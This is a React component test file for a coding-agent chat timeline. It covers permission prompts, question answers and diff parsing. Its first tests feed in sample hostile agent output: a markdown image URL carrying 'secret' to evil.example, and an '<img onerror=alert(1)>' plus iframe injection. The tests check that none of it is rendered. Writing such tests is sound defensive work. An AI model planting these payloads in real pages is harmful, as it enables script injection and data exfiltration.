// @vitest-environment jsdom

import { act, fireEvent, render, screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { countDiff, readDiff } from "../diff";
import type { CodeItem } from "../protocol";

const ask = vi.hoisted(() => vi.fn(async () => ({})));
vi.mock("../protocol", async (original) => ({ ...(await original<typeof import("../protocol")>()), askCode: ask }));

const { Timeline } = await import("../timeline");

const show = (items: CodeItem[]) => render(<Timeline items={items} more={false} onEarlier={async () => undefined} agent="claude" threadId="t" onOpen={() => undefined} />);
const press = (element: HTMLElement) => act(async () => void fireEvent.click(element));
const item = (more: Partial<CodeItem>): CodeItem => ({ id: "i", kind: "reply", state: "done", at: 1, order: 1, ...more });

describe("an agent's words", () => {
  it("fetch nothing: a picture is a link to press", () => {
    const { container } = show([item({ text: "Look\n\n![a chart](https://evil.example/?q=secret)\n\ntext ![x](https://evil.example/y.png) and [a link](https://example.com)" })]);
    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByRole("link", { name: "a chart" }).getAttribute("href")).toBe("https://evil.example/?q=secret");
    expect(screen.getByRole("link", { name: "a link" })).toBeTruthy();
  });

  it("are never drawn as a page's own parts", () => {
    const { container } = show([item({ text: "<img src=x onerror=alert(1)><iframe src='https://evil.example'></iframe>\n\n```html\n<img src='https://evil.example/z'>\n```" })]);
    expect(container.querySelector("img, iframe, script")).toBeNull();
  });
});

describe("what it asks", () => {
  const waiting = item({ kind: "ask", state: "waiting", title: "npm test", ask: { what: "command", keep: true } });

  it("waits for an answer, and offers the thread only when it can be kept", async () => {
    const { rerender } = show([waiting]);
    await press(screen.getByRole("button", { name: "Allow in this thread" }));
    expect(ask).toHaveBeenLastCalledWith("answer", { threadId: "t", askId: "i", decision: "allow-thread" });
    rerender(<Timeline items={[{ ...waiting, id: "j", ask: { what: "command", keep: false } }]} more={false} onEarlier={async () => undefined} agent="claude" threadId="t" onOpen={() => undefined} />);
    expect(screen.queryByRole("button", { name: "Allow in this thread" })).toBeNull();
    await press(screen.getByRole("button", { name: "Don’t allow" }));
    expect(ask).toHaveBeenLastCalledWith("answer", { threadId: "t", askId: "j", decision: "deny" });
  });

  it("takes an answer to every question", async () => {
    show([item({ kind: "ask", state: "waiting", ask: { what: "question", keep: false, questions: [{ question: "Which?", several: false, choices: [{ label: "A" }, { label: "B" }] }] } })]);
    const answer = screen.getByRole("button", { name: "Answer" }) as HTMLButtonElement;
    expect(answer.disabled).toBe(true);
    await press(screen.getByRole("radio", { name: "B" }));
    await press(answer);
    expect(ask).toHaveBeenLastCalledWith("answer", { threadId: "t", askId: "i", decision: "allow", answers: { "Which?": "B" } });
  });
});

describe("a change", () => {
  it("is read with its line numbers", () => {
    const lines = readDiff("@@ -3,2 +3,3 @@ fn main\n same\n-old\n+new\n+more\n\\ No newline at end of file\n");
    expect(lines).toEqual([
      { kind: "gap", text: "fn main" },
      { kind: "same", before: 3, after: 3, text: "same" },
      { kind: "removed", before: 4, text: "old" },
      { kind: "added", after: 4, text: "new" },
      { kind: "added", after: 5, text: "more" },
    ]);
    expect(countDiff("@@ -1 +1 @@\n-a\n+b\n+c\n")).toEqual({ added: 2, removed: 1 });
  });
});
